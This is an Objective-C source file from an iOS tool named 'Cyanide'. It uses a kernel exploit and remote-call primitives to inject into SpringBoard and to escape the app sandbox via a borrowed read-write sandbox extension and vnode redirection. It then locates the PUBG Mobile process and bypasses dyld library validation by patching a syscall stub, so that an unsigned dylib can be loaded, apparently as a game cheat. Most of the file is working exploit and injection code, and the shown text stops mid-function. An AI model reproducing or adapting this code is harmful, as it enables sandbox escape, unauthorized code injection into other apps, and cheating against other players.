////
//  ViewController.m
//  Cyanide
//
//  Created by seo on 3/24/26.
//

#import "ViewController.h"
#import "LogTextView.h"
#import "SettingsViewController.h"
#import "kexploit/kexploit_opa334.h"
#import "kexploit/krw.h"
#import "kexploit/kutils.h"
#import "kexploit/vnode.h"
#import "kexploit/offsets.h"
#import "kpf/patchfinder.h"
#import "utils/hexdump.h"
#import "utils/process.h"
#import "utils/sandbox.h"
#import "TaskRop/RemoteCall.h"
#import "TaskRop/PAC.h"
#import "research/amfi_research.h"
#import "research/vnode_research.h"
#import "research/sandbox_research.h"


#import <sys/mount.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <sys/utsname.h>
#import <copyfile.h>
#import <dlfcn.h>
#import <string.h>
#import <strings.h>
#import <mach/mach_time.h>
#import <mach-o/loader.h>

extern kern_return_t mach_vm_protect(vm_map_t target_task,
                                     mach_vm_address_t address,
                                     mach_vm_size_t size,
                                     boolean_t set_maximum,
                                     vm_prot_t new_protection);

extern bool gIsPACSupported;
extern bool gIsA18Above;
extern uint32_t off_task_task_exc_guard;
extern uint32_t off_thread_t_tro;
extern uint32_t off_thread_ast;
extern uint32_t off_thread_machine_jop_pid;
extern uint32_t off_thread_machine_rop_pid;
extern uint32_t off_thread_mach_exc_info_code;
extern uint32_t off_thread_mach_exc_info_os_reason;
extern uint32_t off_thread_mach_exc_info_exception_type;

static uint64_t remote_alloc_str(const char *str)
{
    uint64_t len = strlen(str) + 1;
    uint64_t buf = do_remote_call_stable(5, "malloc", len, 0,0,0,0,0,0,0);
    if (buf) remote_writeStr(buf, str);
    return buf;
}

static uint64_t remote_sel(const char *name)
{
    uint64_t str = remote_alloc_str(name);
    uint64_t sel = do_remote_call_stable(5, "sel_registerName", str, 0,0,0,0,0,0,0);
    do_remote_call_stable(5, "free", str, 0,0,0,0,0,0,0);
    return sel;
}

static uint64_t remote_getClass(const char *name)
{
    uint64_t str = remote_alloc_str(name);
    uint64_t cls = do_remote_call_stable(5, "objc_getClass", str, 0,0,0,0,0,0,0);
    do_remote_call_stable(5, "free", str, 0,0,0,0,0,0,0);
    return cls;
}

static uint64_t remote_msg(uint64_t obj, uint64_t sel,
    uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3)
{
    return do_remote_call_stable(5, "objc_msgSend",
        obj, sel, a0, a1, a2, a3, 0, 0);
}

void five_icon_dock(void)
{
    init_remote_call("SpringBoard", false);
    printf("[5ICON] Starting...\n");

    uint64_t selShared    = remote_sel("sharedInstance");
    uint64_t selIconMgr   = remote_sel("iconManager");
    uint64_t selDockView  = remote_sel("dockListView");
    uint64_t selModel     = remote_sel("model");
    uint64_t selModel2    = remote_sel("iconListModel");
    uint64_t selGridGet   = remote_sel("gridSize");
    uint64_t selGridSet   = remote_sel("setGridSize:");
    uint64_t selLayout    = remote_sel("layout");
    uint64_t selLayoutCfg = remote_sel("layoutConfiguration");
    uint64_t selSetCols   = remote_sel("setNumberOfPortraitColumns:");
    uint64_t selPerform   = remote_sel("performSelectorOnMainThread:withObject:waitUntilDone:");
    uint64_t selSetNeedsLayout = remote_sel("setNeedsLayout");

    printf("[5ICON] Selectors registered\n");
    usleep(100000);  // 100ms — 런타임 락 안정화 대기

    // Step 1: SBIconController 클래스 → sharedInstance
    uint64_t cls = remote_getClass("SBIconController");
    if (!cls) { printf("[5ICON] SBIconController not found\n"); return; }
    usleep(50000);

    uint64_t ctrl = remote_msg(cls, selShared, 0,0,0,0);
    if (!ctrl) { printf("[5ICON] sharedInstance failed\n"); return; }
    printf("[5ICON] ctrl = 0x%llx\n", ctrl);
    usleep(50000);

    // Step 2: iconManager → dockListView
    uint64_t mgr = remote_msg(ctrl, selIconMgr, 0,0,0,0);
    usleep(50000);

    uint64_t dock = 0;
    if (mgr) dock = remote_msg(mgr, selDockView, 0,0,0,0);
    if (!dock) dock = remote_msg(ctrl, selDockView, 0,0,0,0);
    if (!dock) { printf("[5ICON] dockListView not found\n"); return; }
    printf("[5ICON] dock = 0x%llx\n", dock);
    usleep(50000);

    // Step 3: model → setGridSize: (columns = 5)
    uint64_t model = remote_msg(dock, selModel, 0,0,0,0);
    if (!model) model = remote_msg(dock, selModel2, 0,0,0,0);
    if (model) {
        uint64_t oldGrid = remote_msg(model, selGridGet, 0,0,0,0) & 0xFFFFFFFF;
        uint64_t newGrid = (oldGrid & 0xFFFF0000) | 5;
        usleep(50000);
        remote_msg(model, selGridSet, newGrid, 0,0,0);
        printf("[5ICON] gridSize 0x%llx -> 0x%llx\n", oldGrid, newGrid);
    }
    usleep(50000);

    // [dock performSelectorOnMainThread:@selector(setNeedsLayout) withObject:nil waitUntilDone:NO]
    remote_msg(dock, selPerform, selSetNeedsLayout, 0 /*nil*/, 0 /*NO*/, 0);

    printf("[5ICON] done\n");
    destroy_remote_call();
}

int escape_sbx_demo(void) {
    NSString *mountPath = [NSString stringWithFormat:@"%@%@", NSHomeDirectory(), @"/Documents/sbx_escaped"];
    [[NSFileManager defaultManager] removeItemAtPath:mountPath error:nil];
    [[NSFileManager defaultManager] createDirectoryAtPath:mountPath withIntermediateDirectories:NO attributes:nil error:nil];
    
    uint64_t orig_to_v_data = vnode_redirect_folder(mountPath.UTF8String, "/private/var/mobile/Media");
        
    NSArray *folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:mountPath error:nil];
    for (NSString *fileName in folderContents) {
        NSLog(@"fileName: %@", fileName);
    }
    vnode_unredirect_folder(mountPath.UTF8String, orig_to_v_data);
    
    return 0;
}

extern uint64_t g_kernel_slide;
extern int64_t sandbox_extension_consume(const char *extension_token);
int escape_sbx_demo2_in_session(void) {
    uint64_t memRemote = remote_call_trojan_mem();
    if (!memRemote) {
        printf("[%s:%d] no active remote-call session\n", __FUNCTION__, __LINE__);
        return -1;
    }

    uint64_t pathRemote = memRemote;
    remote_writeStr(pathRemote, "/");

    const char* appSandboxReadExt = "com.apple.app-sandbox.read-write";
    uint64_t sandboxExtensionEntry = memRemote + 0x100;
    remote_writeStr(sandboxExtensionEntry, appSandboxReadExt);

    printf("[SBX] Asking SpringBoard to issue r/w token for \"/\" (com.apple.app-sandbox.read-write).\n");
    uint64_t tokenRemote = do_remote_call_stable(1000, "sandbox_extension_issue_file", sandboxExtensionEntry, pathRemote, 0, 0, 0, 0, 0, 0);
    if (!tokenRemote) {
        return -1;
    }

    char token[0x1000];
    BOOL gotToken = NO;
    const uint64_t trySizes[] = { 0x1000, 0x800, 0x400, 0x200, 0x100, 0x40 };
    for (size_t i = 0; i < sizeof(trySizes) / sizeof(trySizes[0]); i++) {
        memset(token, 0, sizeof(token));
        if (!remote_read(tokenRemote, token, trySizes[i])) continue;
        token[sizeof(token) - 1] = '\0';
        if (token[0] != '\0') {
            gotToken = YES;
            break;
        }
    }
    do_remote_call_stable(100, "free", tokenRemote, 0, 0, 0, 0, 0, 0, 0);
    if (!gotToken) {
        printf("[SBX] failed to read sandbox token safely\n");
        return -1;
    }

    printf("[SBX] Token received; consuming in-process.\n");
    int64_t handle = sandbox_extension_consume(token);
    if (handle < 0) {
        return -1;
    }
    printf("[SBX] Extension consumed (handle=%lld); filesystem sandbox lifted.\n", handle);

    return 0;
}

int escape_sbx_demo3(void) {
    if(patch_sandbox_ext() == 0) {
        printf("successfully patched sbx extension\n");
    } else {
        printf("failed to patch sbx extension...\n");
    }
    return 0;
}


@interface ViewController ()

@property (strong, nonatomic) IBOutlet UITextView *logView;

@end

@implementation ViewController

- (void)viewDidLoad {
    [super viewDidLoad];

    if ([[NSUserDefaults standardUserDefaults] boolForKey:kSettingsAutoRunKexploit]) {
        settings_run_actions();
    }

    return;
    // Do any additional setup after loading the view.
    
//    kexploit_opa334();
//    escape_sbx_demo2();
//    return;
    kexploit_opa334();
//    escape_sbx_demo3();
//    research_sandbox(proc_self());
    borrow_sandbox_ext("sysdiagnosed");
//    escape_sbx_demo2();
//    research_sandbox(proc_self());
    research_amfi(proc_self());
    research_amfi(proc_find_by_name("misd"));
    
    

    printf("Listing /var/mobile ...\n");
    NSArray *folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var/mobile" error:nil];
    for (NSString *fileName in folderContents) {
        printf("%s\n", fileName.UTF8String);
    }
    puts("");
    
    printf("Listing /var/containers/Bundle/Application ...\n");
    folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var/containers/Bundle/Application" error:nil];
    for (NSString *fileName in folderContents) {
        printf("%s\n", fileName.UTF8String);
    }
    puts("");
    
    printf("Listing /var/ ...\n");
    folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var" error:nil];
    for (NSString *fileName in folderContents) {
        printf("%s\n", fileName.UTF8String);
    }
    puts("");
}


@end

//=====================================================================
//  BenchL — standalone IPA that attaches to the stock PUBG process.
//  Flow: kexploit_opa334() → borrow SpringBoard sandbox extension (rw /)
//        → stage Bench.dylib in PUBG's Documents → remote dlopen in
//        ShadowTrackerExtra.
//=====================================================================
#import <stdarg.h>

static UITextView *g_bench_log_view = nil;

static void benchl_log(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[BENCHL] %@", msg);
    NSString *persistLine = [msg stringByAppendingString:@"\n"];
    log_write(persistLine.UTF8String);
    dispatch_async(dispatch_get_main_queue(), ^{
        UITextView *tv = g_bench_log_view;
        if (!tv) return;
        NSString *next = [tv.text stringByAppendingFormat:@"%@\n", msg];
        tv.text = next;
        if (next.length > 0) {
            [tv scrollRangeToVisible:NSMakeRange(next.length - 1, 1)];
        }
    });
}

static NSString *benchl_sysctl_string(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0 || size > 1024) {
        return @"?";
    }
    char *buf = calloc(1, size + 1);
    if (!buf) return @"?";
    if (sysctlbyname(name, buf, &size, NULL, 0) != 0) {
        free(buf);
        return @"?";
    }
    buf[size] = '\0';
    NSString *value = [NSString stringWithUTF8String:buf] ?: @"?";
    free(buf);
    return value;
}

static uint64_t benchl_sysctl_u64(const char *name) {
    uint64_t value = 0;
    size_t size = sizeof(value);
    if (sysctlbyname(name, &value, &size, NULL, 0) != 0) {
        return 0;
    }
    return value;
}

static NSString *benchl_sha256(NSData *data) {
    if (data.length == 0) return @"-";
    // FNV-1a 64-bit fallback fingerprint (no CommonCrypto dependency surprises in this target).
    uint64_t hash = 1469598103934665603ULL;
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    for (NSUInteger i = 0; i < data.length; i++) {
        hash ^= bytes[i];
        hash *= 1099511628211ULL;
    }
    return [NSString stringWithFormat:@"fnv1a64:%016llx", hash];
}

static void benchl_log_device_info(void) {
    struct utsname uts;
    memset(&uts, 0, sizeof(uts));
    uname(&uts);
    NSString *machine = benchl_sysctl_string("hw.machine");
    uint64_t cpuFamily = benchl_sysctl_u64("hw.cpufamily");
    NSString *os = [[NSProcessInfo processInfo] operatingSystemVersionString] ?: @"?";
    benchl_log(@"device uts=%s machine=%@ cpu_family=0x%llx os=%@ PAC=%d A18+=%d",
               uts.machine, machine, (unsigned long long)cpuFamily, os,
               gIsPACSupported ? 1 : 0, gIsA18Above ? 1 : 0);
    benchl_log(@"offsets exc_guard=0x%x tro=0x%x ast=0x%x rop=0x%x jop=0x%x mach_exc(code/os/type)=0x%x/0x%x/0x%x",
               off_task_task_exc_guard, off_thread_t_tro, off_thread_ast,
               off_thread_machine_rop_pid, off_thread_machine_jop_pid,
               off_thread_mach_exc_info_code, off_thread_mach_exc_info_os_reason,
               off_thread_mach_exc_info_exception_type);
}

// Chỉ chứa các bundle ID PUBG thực sự cần thiết
static NSArray<NSString *> *benchl_pubg_bundles(void) {
    // Uu tien PUBG Mobile VN ban App Store hien tai (vn.vng.pubgmobile),
    // sau do cac ban/ten bundle khac da tung gap.
    return @[ @"vn.vng.pubgmobile",
              @"vn.com.vng.pubgmobile",
              @"com.tencent.ig",
              @"vn.com.vng.zingalo",
              @"com.vng.pubgmobile",
              @"com.pubg.krmobile",
              @"com.rekoo.pubgm",
              @"com.tencent.igce",
              @"com.tencent.igtw" ];
}

static uint64_t benchl_find_proc_matching(const char *name);

static NSString *benchl_find_pubg_container(NSString *preferredBundleId) {
    NSString *base = @"/var/mobile/Containers/Data/Application";
    NSArray<NSString *> *wanted = benchl_pubg_bundles();
    NSError *listErr = nil;
    NSArray<NSString *> *dirs = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:base error:&listErr];
    benchl_log(@"containers listed=%lu", (unsigned long)dirs.count);
    NSMutableDictionary<NSString *, NSString *> *containers = [NSMutableDictionary dictionary];
    for (NSString *d in dirs) {
        NSString *metaPath = [base stringByAppendingPathComponent:
            [d stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"]];
        NSDictionary *meta = [NSDictionary dictionaryWithContentsOfFile:metaPath];
        NSString *ident = meta[@"MCMMetadataIdentifier"];
        if (!ident) continue;
        if ([wanted containsObject:ident]) {
            NSString *path = [base stringByAppendingPathComponent:d];
            if (!containers[ident]) {
                containers[ident] = path;
                benchl_log(@"found container id=%@", ident);
            }
        }
    }
    if (preferredBundleId.length > 0 && containers[preferredBundleId]) {
        benchl_log(@"matched container id=%@ (preferred)", preferredBundleId);
        return containers[preferredBundleId];
    }
    for (NSString *bid in wanted) {
        if (containers[bid]) {
            benchl_log(@"matched container id=%@", bid);
            return containers[bid];
        }
    }
    benchl_log(@"no PUBG container matched");
    return nil;
}

// Tim executable thuc te cua PUBG tu Info.plist trong Bundle container.
// Ten process tren iOS co the khac bundle id / ten hien thi.
static NSString *benchl_find_pubg_bundle_executable(NSString **outBundleId) {
    NSString *base = @"/var/containers/Bundle/Application";
    NSArray<NSString *> *wanted = benchl_pubg_bundles();
    NSArray<NSString *> *dirs = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:base error:nil];
    NSMutableDictionary<NSString *, NSString *> *executables = [NSMutableDictionary dictionary];
    for (NSString *d in dirs) {
        NSString *dirPath = [base stringByAppendingPathComponent:d];
        NSArray<NSString *> *entries = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dirPath error:nil];
        for (NSString *e in entries) {
            if (![e hasSuffix:@".app"]) continue;
            NSString *infoPath = [[dirPath stringByAppendingPathComponent:e] stringByAppendingPathComponent:@"Info.plist"];
            NSDictionary *info = [NSDictionary dictionaryWithContentsOfFile:infoPath];
            NSString *bid = info[@"CFBundleIdentifier"];
            if (![bid isKindOfClass:[NSString class]] || ![wanted containsObject:bid]) continue;
            id exeObj = info[@"CFBundleExecutable"];
            if (![exeObj isKindOfClass:[NSString class]] || [(NSString *)exeObj length] == 0) {
                benchl_log(@"bundle %@ has no CFBundleExecutable", bid);
                continue;
            }
            NSString *exe = (NSString *)exeObj;
            if (!executables[bid]) {
                executables[bid] = exe;
                benchl_log(@"bundle %@ -> executable=%@", bid, exe);
            }
        }
    }
    if (executables.count == 0) {
        benchl_log(@"no installed PUBG bundle found");
        return nil;
    }
    // Chon bundle theo thu tu uu tien neu process cua no dang chay.
    for (NSString *bid in wanted) {
        NSString *exe = executables[bid];
        if (!exe) continue;
        if (benchl_find_proc_matching(exe.UTF8String)) {
            benchl_log(@"selected running PUBG bundle id=%@ executable=%@", bid, exe);
            if (outBundleId) *outBundleId = bid;
            return exe;
        }
    }
    // Khong co process nao song: van chon bundle uu tien cao nhat da cai.
    for (NSString *bid in wanted) {
        NSString *exe = executables[bid];
        if (!exe) continue;
        benchl_log(@"selected installed PUBG bundle id=%@ executable=%@", bid, exe);
        if (outBundleId) *outBundleId = bid;
        return exe;
    }
    return nil;
}

static uint64_t benchl_find_proc_matching(const char *name) {
    if (!name || !name[0]) return 0;
    uint64_t proc = proc_find_by_name(name);
    if (proc) return proc;

    // iOS co the cat ten process trong p_name; so khop theo prefix 15 ky tu.
    size_t len = strlen(name);
    size_t prefixLen = len > 15 ? 15 : len;
    if (prefixLen == 0) return 0;
    uint64_t start = proc_self();
    for (int dir = 0; dir < 2; dir++) {
        uint64_t cur = start;
        for (int i = 0; i < 4096 && is_kaddr_valid(cur); i++) {
            char *pn = proc_get_p_name(cur);
            if (pn && pn[0] && strncasecmp(pn, name, prefixLen) == 0) {
                benchl_log(@"fuzzy process match: want=%s actual=%s", name, pn);
                return cur;
            }
            uint64_t next = kread64(cur + (dir == 0 ? off_proc_p_list_le_next : off_proc_p_list_le_prev));
            if (!is_kaddr_valid(next) || next == cur) break;
            cur = next;
        }
    }
    return 0;
}

static void benchl_log_pubg_like_processes(const char *hint) {
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    NSString *hintStr = hint ? [NSString stringWithUTF8String:hint].lowercaseString : @"";
    uint64_t start = proc_self();
    for (int dir = 0; dir < 2; dir++) {
        uint64_t cur = start;
        for (int i = 0; i < 4096 && is_kaddr_valid(cur); i++) {
            char *pn = proc_get_p_name(cur);
            if (pn && pn[0]) {
                NSString *n = [NSString stringWithUTF8String:pn];
                NSString *l = n.lowercaseString;
                BOOL match = [l containsString:@"shadow"] || [l containsString:@"pubg"] ||
                             [l containsString:@"zing"] || [l containsString:@"tracker"] ||
                             [l containsString:@"extra"] || [l containsString:@"mobile"];
                if (!match && hintStr.length >= 4) {
                    match = [l containsString:[hintStr substringToIndex:4]];
                }
                if (match && ![seen containsObject:n]) {
                    [seen addObject:n];
                    uint32_t pid = kread32(cur + off_proc_p_pid);
                    benchl_log(@"proc candidate: %@ pid=%u", n, pid);
                }
            }
            uint64_t next = kread64(cur + (dir == 0 ? off_proc_p_list_le_next : off_proc_p_list_le_prev));
            if (!is_kaddr_valid(next) || next == cur) break;
            cur = next;
        }
    }
    benchl_log(@"proc candidates found=%lu", (unsigned long)seen.count);
}

// Mảng tên process PUBG có thể chạy trên iOS 18.5 - thử theo thứ tự
static const char *PUBGProcessNames[] = {
    "ShadowTrackerExtra",
    "PUBGMobile",
    "PUBG",
    "ShadowTracker"
};

static int benchl_try_attach_processes(NSString *bundleExecutable) {
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    if (bundleExecutable.length > 0) {
        if (![candidates containsObject:bundleExecutable]) [candidates addObject:bundleExecutable];
        if (bundleExecutable.length > 16 && ![candidates containsObject:[bundleExecutable substringToIndex:16]])
            [candidates addObject:[bundleExecutable substringToIndex:16]];
        if (bundleExecutable.length > 15 && ![candidates containsObject:[bundleExecutable substringToIndex:15]])
            [candidates addObject:[bundleExecutable substringToIndex:15]];
    }
    for (int i = 0; i < 4; i++) {
        NSString *n = [NSString stringWithUTF8String:PUBGProcessNames[i]];
        if (![candidates containsObject:n]) [candidates addObject:n];
    }

    int attached = 0;
    NSMutableSet<NSNumber *> *triedPids = [NSMutableSet set];
    NSMutableSet<NSNumber *> *triedProcs = [NSMutableSet set];
    for (NSString *candidate in candidates) {
        const char *cname = candidate.UTF8String;
        uint64_t proc = benchl_find_proc_matching(cname);
        if (!proc) {
            benchl_log(@"failed to find process=%s", cname);
            continue;
        }
        uint32_t pid = kread32(proc + off_proc_p_pid);
        NSNumber *procKey = [NSNumber numberWithUnsignedLongLong:proc];
        NSNumber *pidKey = [NSNumber numberWithUnsignedInt:pid];
        if ([triedProcs containsObject:procKey] ||
            (pid != 0 && [triedPids containsObject:pidKey])) {
            benchl_log(@"skip duplicate process=%s pid=%u proc=0x%llx (already attempted)",
                       cname, pid, (unsigned long long)proc);
            continue;
        }
        [triedProcs addObject:procKey];
        if (pid != 0) [triedPids addObject:pidKey];

        uint64_t task = proc_task(proc);
        uint32_t excGuard = 0;
        if (is_kaddr_valid(task) && off_task_task_exc_guard) {
            excGuard = kread32(task + off_task_task_exc_guard);
        }
        char actualName[64] = {0};
        const char *pn = proc_get_p_name(proc);
        if (pn && pn[0]) strlcpy(actualName, pn, sizeof(actualName));
        const char *targetName = actualName[0] ? actualName : cname;
        benchl_log(@"found process=%s (candidate=%s) pid=%u proc=0x%llx task=0x%llx exc_guard=0x%x",
                   targetName, cname, pid, (unsigned long long)proc,
                   (unsigned long long)task, excGuard);
        g_RC_targetProcOverride = proc;
        uint64_t startNs = mach_absolute_time();
        int initRc = init_remote_call(targetName, false);
        uint64_t endNs = mach_absolute_time();
        static mach_timebase_info_data_t tb;
        if (tb.denom == 0) mach_timebase_info(&tb);
        uint64_t elapsedMs = ((endNs - startNs) * tb.numer / tb.denom) / 1000000ULL;
        if (initRc == 0) {
            g_RC_targetProcOverride = 0;
            benchl_log(@"attached to process=%s, pid=%d (init=%llums)",
                       cname, remote_call_current_pid(), (unsigned long long)elapsedMs);
            attached = 1;
            break;
        } else {
            RemoteCallInitFailure failure = remote_call_last_init_failure();
            uint32_t failurePid = remote_call_last_init_failure_pid();
            const char *failureDesc = remote_call_init_failure_description(failure);
            const char *lastErr = remote_call_last_error();
            uint64_t afterProc = benchl_find_proc_matching(cname);
            uint32_t afterPid = 0;
            if (afterProc && is_kaddr_valid(afterProc + off_proc_p_pid)) {
                afterPid = kread32(afterProc + off_proc_p_pid);
            }
            g_RC_targetProcOverride = 0;
            benchl_log(@"failed to attach to process=%s init_rc=%d failure=%u(%s) failure_pid=%u elapsed=%llums after_proc=0x%llx after_pid=%u",
                       cname, initRc, (unsigned)failure, failureDesc ?: "?", failurePid,
                       (unsigned long long)elapsedMs, (unsigned long long)afterProc, afterPid);
            if (lastErr && lastErr[0]) {
                benchl_log(@"attach last_error: %s", lastErr);
            }
            // A failed init can leave stale local RemoteCall state behind.
            // Drop it before trying the next process name.
            if (remote_call_has_local_state()) {
                abandon_remote_call();
                benchl_log(@"abandoned stale local RemoteCall state after failed attach");
            }
        }
    }
    if (!attached) {
        benchl_log(@"PUBG process not running");
        benchl_log_pubg_like_processes(bundleExecutable ? bundleExecutable.UTF8String : NULL);
    }
    return attached;
}

//=====================================================================
//  Remote dyld Library Validation bypass.
//
//  PUBG is a plain arm64 process, but dyld's private syscall stub
//  dyld_fcntl is still present in the shared cache.  dyld calls it with
//  F_CHECK_LV (98) immediately after registering the signature.  The stub
//  is:
//
//      mov x16, #92
//      svc #0x80
//      ret
//
//  We redirect only the final ret to a 16-byte cave.  The real syscall still
//  runs (important for F_ADDFILESIGS_RETURN), then the cave preserves its
//  result for every command except F_CHECK_LV, whose EPERM result is turned
//  into success:
//
//      cmp x1, #98
//      b.ne real_return
//      mov x0, #0
//  real_return:
//      ret
//=====================================================================

#define BLV_F_CHECK_LV              98
#define BLV_TASK_DYLD_INFO          17
#define BLV_NOP_INST                0xD503201Fu
#ifndef VM_PROT_COPY
#define VM_PROT_COPY                0x10
#endif

typedef struct {
    uint64_t start;
    uint64_t end;
    char seg[16];
    char name[16];
} blv_section_range_t;

static uint32_t blv_read32(uint64_t addr) {
    uint32_t value = 0;
    remote_read(addr, &value, sizeof(value));
    return value;
}

static uint64_t blv_remote_task_port(void) {
    static uint64_t cachedPort = 0;
    if (cachedPort) return cachedPort;

    // mach_task_self_ is an exported data symbol in libsystem_kernel.  The
    // shared cache is at the same slide in the target, so the local dlsym
    // address is also the remote address of the per-process port name.
    void *symbol = dlsym(RTLD_DEFAULT, "mach_task_self_");
    if (!symbol) {
        benchl_log(@"[LV] dlsym(mach_task_self_) failed");
        return 0;
    }

    uint32_t port = 0;
    uint64_t symbolAddr = (uint64_t)(uintptr_t)symbol;
    if (!remote_read(symbolAddr, &port, sizeof(port)) || port == 0) {
        benchl_log(@"[LV] cannot read remote mach_task_self_ at 0x%llx", symbolAddr);
        return 0;
    }

    cachedPort = port;
    benchl_log(@"[LV] mach_task_self_ var=0x%llx remote port=0x%x", symbolAddr, port);
    return cachedPort;
}

static uint64_t blv_remote_page_size(void) {
    uint64_t pageSize = do_remote_call_stable(10, "getpagesize", 0,0,0,0,0,0,0,0);
    if (pageSize < 4096 || pageSize > 65536) pageSize = 4096;
    return pageSize;
}

static void blv_log_csflags(int pid) {
    enum { BLV_CS_OPS_TEAMID = 14, BLV_CS_OPS_CLEAR_LV = 15 };

    uint64_t buf = do_remote_call_stable(10, "malloc", 512, 0,0,0,0,0,0,0);
    if (!buf) return;

    uint8_t zero[512] = {0};
    remote_write(buf, zero, sizeof(zero));

    // CS_OPS_STATUS == 0.
    uint64_t result = do_remote_call_stable(10, "csops",
                                            (uint64_t)pid, 0, buf, 4,
                                            0,0,0,0);
    uint32_t flags = blv_read32(buf);
    benchl_log(@"[LV] csops(pid=%d, STATUS) -> %lld flags=0x%08x",
               pid, (long long)(int64_t)result, flags);

    // Best-effort Team ID diagnostic.
    uint64_t teamResult = do_remote_call_stable(10, "csops",
                                                (uint64_t)pid,
                                                BLV_CS_OPS_TEAMID,
                                                buf + 64, 256,
                                                0,0,0,0);
    char team[256] = {0};
    remote_read(buf + 64, team, sizeof(team) - 1);
    benchl_log(@"[LV] csops TEAMID -> %lld team='%s'",
               (long long)(int64_t)teamResult, team);

    // iOS normally rejects this with ENOTSUP, but trying it is harmless and
    // gives one extra chance on builds where the operation is available.
    uint64_t clearResult = do_remote_call_stable(10, "csops",
                                                 (uint64_t)pid,
                                                 BLV_CS_OPS_CLEAR_LV,
                                                 0, 0,
                                                 0,0,0,0);
    benchl_log(@"[LV] csops CLEAR_LV -> %lld",
               (long long)(int64_t)clearResult);

    do_remote_call_stable(5, "free", buf, 0,0,0,0,0,0,0);
}

static uint64_t blv_remote_dyld_base(uint64_t taskPort) {
    uint64_t infoBuf = do_remote_call_stable(10, "malloc", 96, 0,0,0,0,0,0,0);
    if (!infoBuf) return 0;

    uint8_t zero[96] = {0};
    remote_write(infoBuf, zero, sizeof(zero));

    // struct task_dyld_info is 24 bytes; the count argument is a separate
    // natural_t and must be initialised to TASK_DYLD_INFO_COUNT (6).
    uint32_t initialCount = 6;
    remote_write(infoBuf + 32, &initialCount, sizeof(initialCount));

    uint64_t kr = do_remote_call_stable(20, "task_info",
                                        taskPort, BLV_TASK_DYLD_INFO,
                                        infoBuf, infoBuf + 32,
                                        0,0,0,0);

    uint8_t out[40] = {0};
    remote_read(infoBuf, out, sizeof(out));
    uint64_t allInfoAddr = 0;
    uint64_t allInfoSize = 0;
    uint32_t format = 0;
    memcpy(&allInfoAddr, out + 0, sizeof(allInfoAddr));
    memcpy(&allInfoSize, out + 8, sizeof(allInfoSize));
    memcpy(&format, out + 16, sizeof(format));
    uint32_t usedCount = blv_read32(infoBuf + 32);

    benchl_log(@"[LV] task_info(DYLD) kr=%llu info=0x%llx size=%llu fmt=%u count=%u",
               kr, allInfoAddr, allInfoSize, format, usedCount);

    uint64_t dyldBase = 0;
    if (kr == 0 && allInfoAddr) {
        uint8_t infos[0x40] = {0};
        if (remote_read(allInfoAddr, infos, sizeof(infos))) {
            uint32_t version = 0;
            uint32_t imageCount = 0;
            memcpy(&version, infos + 0, sizeof(version));
            memcpy(&imageCount, infos + 4, sizeof(imageCount));
            memcpy(&dyldBase, infos + 0x20, sizeof(dyldBase));
            benchl_log(@"[LV] all_image_infos@0x%llx version=%u images=%u dyld=0x%llx",
                       allInfoAddr, version, imageCount, dyldBase);
        }
    }

    do_remote_call_stable(5, "free", infoBuf, 0,0,0,0,0,0,0);

    if (dyldBase) return dyldBase;

    // Older/private symbol fallback.  A missing symbol only logs and returns 0.
    uint64_t fallbackInfos = do_remote_call_stable(10, "_dyld_get_all_image_infos",
                                                   0,0,0,0,0,0,0,0);
    if (fallbackInfos) {
        uint8_t infos[0x40] = {0};
        if (remote_read(fallbackInfos, infos, sizeof(infos))) {
            memcpy(&dyldBase, infos + 0x20, sizeof(dyldBase));
            benchl_log(@"[LV] _dyld_get_all_image_infos -> 0x%llx dyld=0x%llx",
                       fallbackInfos, dyldBase);
        }
    }
    return dyldBase;
}

static uint64_t blv_find_fcntl_stub(uint64_t dyldBase) {
    const size_t scanSize = 0x80000;
    uint8_t *buffer = (uint8_t *)malloc(scanSize);
    if (!buffer) return 0;

    bool ok = remote_read(dyldBase, buffer, scanSize);
    if (!ok) {
        benchl_log(@"[LV] dyld stub scan read failed at 0x%llx size=0x%zx",
                   dyldBase, scanSize);
        free(buffer);
        return 0;
    }

    // mov x16, #92 ; svc #0x80
    static const uint8_t signature[8] = {
        0x90, 0x0B, 0x80, 0xD2,
        0x01, 0x10, 0x00, 0xD4
    };

    uint64_t found = 0;
    for (size_t offset = 0; offset + 12 <= scanSize; offset += 4) {
        if (memcmp(buffer + offset, signature, sizeof(signature)) != 0) continue;

        // Require the standard third instruction: ret.  This skips an
        // accidental 8-byte match inside unrelated code.
        uint32_t third = 0;
        memcpy(&third, buffer + offset + 8, sizeof(third));
        if (third == 0xD65F03C0u) {
            found = dyldBase + offset;
            break;
        }
    }

    free(buffer);
    return found;
}

static int blv_parse_text_sections(uint64_t dyldBase,
                                   uint64_t *textStart,
                                   uint64_t *textSize,
                                   uint64_t *segmentStart,
                                   uint64_t *segmentSize,
                                   blv_section_range_t *sections,
                                   int sectionCapacity,
                                   int *sectionCount) {
    if (textStart) *textStart = 0;
    if (textSize) *textSize = 0;
    if (segmentStart) *segmentStart = 0;
    if (segmentSize) *segmentSize = 0;
    if (sectionCount) *sectionCount = 0;

    struct mach_header_64 header;
    if (!remote_read(dyldBase, &header, sizeof(header))) {
        benchl_log(@"[LV] cannot read dyld Mach-O header at 0x%llx", dyldBase);
        return -1;
    }
    if (header.magic != MH_MAGIC_64) {
        benchl_log(@"[LV] dyld header magic=0x%x cputype=0x%x (want 0x%x)",
                    header.magic, header.cputype, MH_MAGIC_64);
        return -2;
    }

    uint32_t commandSize = header.sizeofcmds;
    if (commandSize < sizeof(struct load_command) || commandSize > 0x40000) {
        benchl_log(@"[LV] bad dyld sizeofcmds=%u", commandSize);
        return -3;
    }

    uint8_t *commands = (uint8_t *)malloc(commandSize);
    if (!commands) return -4;
